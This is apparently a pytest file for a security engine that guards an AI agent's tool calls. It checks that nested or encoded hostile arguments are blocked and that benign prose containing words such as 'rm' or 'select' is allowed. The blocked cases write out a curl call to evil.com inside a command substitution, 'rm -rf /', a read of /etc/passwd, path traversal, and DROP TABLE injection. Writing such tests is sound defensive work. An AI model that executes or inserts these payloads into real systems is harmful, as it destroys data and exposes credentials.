"""Tests for recursive nested-JSON tool-argument inspection and bounded decoding."""

import json
import pytest

from schemas.models import Decision, ScanBoundary, SecurityEvaluationInput, ToolName


@pytest.mark.parametrize(
    ("tool_name", "args", "expected_path_substr", "expected_rule"),
    [
        (ToolName.READ_FILE, {"path": "workspace/a.txt", "meta": {"hook": "$(curl http://evil.com)"}}, "meta.hook", "TA-004"),
        (ToolName.READ_FILE, {"path": "workspace/a.txt", "items": [{"cmd": "ok; rm -rf /"}]}, "items[0].cmd", "TA-004"),
        (ToolName.READ_FILE, {"path": "workspace/a.txt", "payload": json.dumps({"cmd": "`cat /etc/passwd`"})}, "payload(json).cmd", "TA-004"),
        (ToolName.READ_FILE, {"path": "workspace/a.txt", "nested": {"filepath": "..\\..\\etc\\passwd"}}, "nested.filepath", "TA-001"),
        (ToolName.QUERY_DB, {"query": "SELECT 1&#59; DROP TABLE users"}, "query", "TA-002"),
        (ToolName.QUERY_DB, {"query": "SELECT 1\\x3b DROP TABLE users"}, "query", "TA-002"),
    ],
)
def test_nested_and_decoded_tool_arguments_blocked(
    engine, standard_agent, empty_session, default_policy,
    tool_name: ToolName, args: dict, expected_path_substr: str, expected_rule: str
) -> None:
    req = SecurityEvaluationInput(
        request_id="nested-mal",
        boundary=ScanBoundary.EGRESS,
        agent=standard_agent,
        session=empty_session,
        tool_name=tool_name,
        tool_arguments=args,
        policy_config=default_policy,
    )
    out = engine.evaluate(req)
    assert out.decision == Decision.BLOCK
    assert expected_rule in out.matched_rule_ids
    assert any(expected_path_substr in r for r in out.reasons)


@pytest.mark.parametrize(
    ("tool_name", "args"),
    [
        # 3+ benign nested-JSON cases containing words like "rm" or "select" in prose
        (ToolName.READ_FILE, {"path": "workspace/config.json", "meta": {"note": "Use rm carefully in cleanup docs"}}),
        (ToolName.READ_FILE, {"path": "workspace/ui.json", "items": [{"label": "Please select an option from the dropdown"}]}),
        (ToolName.READ_FILE, {"path": "workspace/raw.json", "payload": json.dumps({"title": "Select team", "tags": ["rm-docs", "v2"]})}),
        (ToolName.QUERY_DB, {"query": "SELECT name FROM projects WHERE status = :s", "params": {"meta": {"note": "select active rows"}}}),
        (ToolName.SEND_EMAIL, {"to": "team@api.internal.corp", "subject": "Notes", "body": "ok", "meta": {"hint": "select &amp; review"}}),
        (ToolName.HTTP_FETCH, {"url": "https://docs.python.org/3/", "meta": {"nested": {"desc": "urllib.parse docs"}}}),
    ],
)
def test_benign_nested_json_configurations_allowed(
    engine, standard_agent, empty_session, default_policy, tool_name: ToolName, args: dict
) -> None:
    req = SecurityEvaluationInput(
        request_id="nested-ben",
        boundary=ScanBoundary.EGRESS,
        agent=standard_agent,
        session=empty_session,
        tool_name=tool_name,
        tool_arguments=args,
        policy_config=default_policy,
    )
    out = engine.evaluate(req)
    assert out.decision == Decision.ALLOW, f"Unexpected FP: {out.reasons}"
